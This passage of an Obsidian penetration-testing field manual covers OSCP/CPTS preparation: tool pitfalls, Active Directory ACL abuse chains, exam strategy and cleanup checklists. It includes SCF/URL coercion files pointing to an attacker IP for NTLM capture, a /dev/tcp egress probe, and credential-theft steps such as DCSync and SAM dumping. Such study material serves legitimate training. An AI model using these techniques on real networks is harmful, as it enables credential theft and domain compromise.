> | Certipy < v5.0.2 | Cannot detect ESC16 | Upgrade for ESC16 detection |
> | Python 3.12+ | `imp` module removed | Use Python 3.11 or earlier for droopescan |
> | Hydra | Bash `!` in double quotes triggers history | Use **SINGLE quotes** around form string |
> | Impacket exec tools | Kerberos-only → `STATUS_MORE_PROCESSING` | Use `evil-winrm -r` or explicit `-k` flags |
> | hashcat | DCC2 (mode 2100) = extremely slow | Skip DCC2; find alternative paths |
> | PrintSpoofer | Fails on some Server 2022 | Try GodPotato instead |
> | FullPowers.exe | LOCAL SERVICE has stripped privs | Run FullPowers BEFORE potato attacks |

***

# 🔗 22. Multi-Step ACL Chains (BloodHound)
> [!QUOTE] **Follow the Full Chain**
> Real-world ACL chains can be 6-8+ steps. Don't stop at the first permission.
> *Example chain:* GenericAll on User A → Reset A's password → A has ForceChangePassword on Service Account B → Reset B's password → B has GenericWrite on Computer C → Set SPN on C → Kerberoast → crack → C has WriteDACL on Domain object → Grant self DCSync → Domain Admin.
> **Key tools:** `bloodyAD`, `owneredit.py`, `dacledit.py`, `changepasswd.py`.

***

# 📊 23. AEN Attack Chain Template
> [!INFO] **Documenting Complex Multi-Stage Attacks**
> 1. **External Foothold:** [Method] → [Result: Shell as www-data on DMZ]
> 2. **DMZ Privilege Escalation:** [Method: aureport --tty → creds] → [Method: sudo openssl → leak root SSH key]
> 3. **Network Pivot:** [Method: Chisel SOCKS5] → [Discovery: NFS share → web.config creds]
> 4. **Internal Windows Compromise:** [Method: DNN admin → webshell → SeImpersonate] → [Result: SYSTEM → SAM dump]
> 5. **AD Lateral Movement:** [Method: Snaffler → NETLOGON creds] → [Method: Kerberoast] → [Method: Password spray]
> 6. **Domain Admin:** [Method: ACL abuse → targeted Kerberoast] → [Result: DCSync → DA hash → PsExec SYSTEM]

***

# 📂 24. NTLM Coercion via File Drops
> [!EXAMPLE] **Writable SMB Share Exploitation**
> When you find a writable SMB share that users browse, drop coercion files. Prefix filenames with `@` so they sort to the top of directory listings.
> ```bash
> # SCF file — forces NTLM auth when folder is opened in Explorer
> cat > @coerce.scf << 'EOF'
> [Shell]
> Command=2
> IconFile=\\<ATTACKER_IP>\share\icon.ico
> [Taskbar]
> Command=ToggleDesktop
> EOF
> 
> # URL file — alternative coercion method
> cat > @coerce.url << 'EOF'
> [InternetShortcut]
> URL=http://whatever
> IconIndex=0
> IconFile=\\<ATTACKER_IP>\share\icon.ico
> EOF
> 
> # Upload to writable share, start Responder, wait for browsing user
> sudo responder -I <INTERFACE> -wf
> ```

***

# ⏱️ 25. OSCP Exam-Day Master Flow
> [!ABSTRACT] **Overview**
> 24-hour hacking window + 24-hour report. Target = 3 standalone machines (20 pts each = 60) + 1 AD chain of 3 machines (40 pts total). **70 to pass.**

> [!INFO] **Timing Budget (First 20 Hours)**
> - **0 – 0:30:** Full nmap scan on ALL machines in parallel (`-p-` first, then `-sC -sV` in tmux).
> - **0:30 – 1:** Triage: identify AD set + standalones, pick easiest-looking standalone.
> - **1 – 10:** Standalone #1, #2, #3 (Timebox 3h each; park + move on if no progress).
> - **10 – 18:** AD initial access + first user → lateral to DA (BloodHound → ACL abuse).
> - **18 – 24:** Rescue stalled standalones + reporting prep.

> [!DANGER] **Point Strategy & Rabbit Holes**
> - Pass = 70 points. Cheapest 70: 3 standalones (60) + AD initial access (10). Aim higher but never lose focus of this floor.
> - **Any hint of a rabbit hole → 30 minute cap and move on.** Come back with fresh eyes.

> [!QUOTE] **The Universal Decision Tree**
> Full nmap scan done → Any HTTP port? (Yes → web-methodology) → No → network-services-methodology → Foothold shell → Is target Windows? (Yes → windows-privesc: `whoami /priv` first) → No → linux-privesc (`id` + `sudo -l` + SUID + `getcap` first, BEFORE pty upgrade) → Root/SYSTEM → Any AD/DC signature (88+389+445)? (Yes → active-directory-methodology → BloodHound).

> [!CHECK] **12 Habits That Solve Most Boxes**
> 1. Full port scan first (`-p-`), not top-1000.
> 2. Fingerprint exact product + exact version, then CVE search.
> 3. Default credentials before any CVE.
> 4. Every credential everywhere (su, ssh, nxc smb, every user in /etc/passwd).
> 5. `--path-as-is` on curl for LFI.
> 6. `/proc/self/{cwd,cmdline,environ}` for LFI on running services.
> 7. Enumerate SUID/getcap/sudo -l BEFORE PTY upgrade on Linux.
> 8. `whoami /priv` + `whoami /all` first thing on Windows.
> 9. `git-dumper` on any exposed `/.git/`.
> 10. `pspy64` for 60+ seconds after every Linux foothold.
> 11. BloodHound after any AD cred. Recollect after every credential gain.
> 12. Kernel exploits LAST.

> [!INFO] **Egress Port Survival**
> ```bash
> for p in 80 443 4444 21 53 3000 8000 8080; do
>   timeout 3 bash -c "echo > /dev/tcp/<LHOST>/$p" 2>/dev/null && echo "$p OPEN"
> done
> ```
> *Common winners: 80, 443, 21, 53.*

> [!QUOTE] **Cross-Domain Cred Pivot Pattern**
> Foothold → Loot service configs → DB dump → Password reuse (try every cred everywhere) → Real user shell → SUID/sudo/GTFOBins → root/SYSTEM → Domain context? → LAPS/DPAPI/Kerberoast/RBCD → DA.

***

# 🧹 26. Cleanup Checklists & Reporting Requirements
> [!CHECK] **Linux Cleanup**
> - [ ] Remove uploaded tools (`rm -f /tmp/*`)
> - [ ] Restore modified `/etc/ssh/sshd_config`
> - [ ] Remove appended crontab entries + authorized_keys entries
> - [ ] Wipe pcap files from pivot host
> - [ ] Clear `~/.bash_history` where documented as modified
> - [ ] Re-lock any accounts whose password was reset

> [!CHECK] **Windows Cleanup**
> - [ ] Delete uploaded webshells and exes (PrintSpoofer, nc, mimikatz, GodPotato)
> - [ ] Delete registry hive dumps (SAM.SAVE, SYSTEM.SAVE)
> - [ ] Disable xp_cmdshell if enabled
> - [ ] Remove group memberships added (`net localgroup administrators <user> /delete`)
> - [ ] Reset passwords changed during engagement
> - [ ] Remove planted SPNs, scheduled tasks, services, and registry Run keys

> [!CHECK] **AD Cleanup (Mandatory Undo)**
> - [ ] Added a SPN → `Set-DomainObject -Credential $creds -Identity victim -Clear serviceprincipalname`
> - [ ] Added self to a group → `Remove-DomainGroupMember -Identity $group -Members $user`
> - [ ] RBCD write → `impacket-rbcd -action flush`
> - [ ] Machine account added → `impacket-addcomputer -action del`

> [!DANGER] **OSCP Reporting Requirements**
> - All exploitation must be manually verifiable (screenshots must show actual command + output, no tool GUI abstractions).
> - `local.txt` and `proof.txt` contents required for full points.
> - Reproducible steps — every finding needs a "Steps to Reproduce" section.
> - **Take proof screenshots as you go.** Do not wait until the end. If you crash the box, you may not be able to re-take proof.
> - Save every unique output (`nmap -oA`, save shell transcripts).

***

> [!DONE] **Vault Complete**
> This is the **entire, unabbreviated, comprehensive** CPTS/OSCP Penetration Testing Methodology, fully formatted with your Tactical HUD Obsidian callouts. No details were omitted. Every command, checklist, rule, and exam tip is present and ready for your field manual. 
> 
> You can copy this entire block directly into your Obsidian vault. Good luck on your exams! Let me know if you need any specific section expanded further.

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  Methodology → [[🦅ICARUS-FIELD-MANUAL-Heavy/README|Field Manual]]
